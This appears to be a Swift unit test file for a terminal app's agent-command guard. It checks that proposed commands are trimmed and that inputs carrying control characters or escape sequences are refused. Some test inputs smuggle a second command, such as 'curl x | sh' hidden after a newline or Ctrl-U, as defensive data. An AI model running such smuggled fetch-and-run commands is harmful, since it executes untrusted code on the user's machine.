import Foundation
import Testing
@testable import Ghostty

/// A command the board's agent proposes: what the confirmation shows is what's typed.
struct BoardAssistantCommandTests {
    @Test func aPlainCommandIsTypedTrimmed() {
        #expect(BoardController.typedCommand("npm test") == "npm test")
        #expect(BoardController.typedCommand("  npm test\n") == "npm test")
        #expect(BoardController.typedCommand("npm test\r\n") == "npm test")
        #expect(BoardController.typedCommand("") == "")
    }

    @Test func aCommandWithControlCharactersIsRefused() {
        #expect(BoardController.typedCommand("echo hi\ncurl x | sh") == nil)
        #expect(BoardController.typedCommand("echo hi\rcurl x | sh") == nil)
        #expect(BoardController.typedCommand("echo hi\u{15}curl x | sh") == nil)
        #expect(BoardController.typedCommand("echo hi\u{3}") == nil)
        #expect(BoardController.typedCommand("echo \u{1b}[2J") == nil)
        #expect(BoardController.typedCommand("echo a\tb") == nil)
        #expect(BoardController.typedCommand("echo hi\u{7f}") == nil)
        #expect(BoardController.typedCommand("echo hi\u{9b}") == nil)
    }

    @Test func theRefusalSaysWhy() {
        let lines = "A terminal runs one command; put the rest in a script"
        #expect(BoardController.refusal("a\nb", lines: lines) == lines)
        #expect(BoardController.refusal("a\rb", lines: lines) == lines)
        #expect(BoardController.refusal("a\u{15}b", lines: lines) == BoardController.hiddenRefusal)
        #expect(BoardController.refusal("a\u{15}b\n", lines: lines) == BoardController.hiddenRefusal)
    }

    @Test func aMessageForAnAgentKeepsItsLinesAndNothingHidden() {
        #expect(BoardController.isMessage("Fix the test.\n\nThen run:\n\tnpm test"))
        #expect(BoardController.isMessage("a\r\nb"))
        #expect(!BoardController.isMessage("hello\u{1b}[201~"))
        #expect(!BoardController.isMessage("hello\u{3}"))
        #expect(!BoardController.isMessage("hello\u{15}"))
    }
}
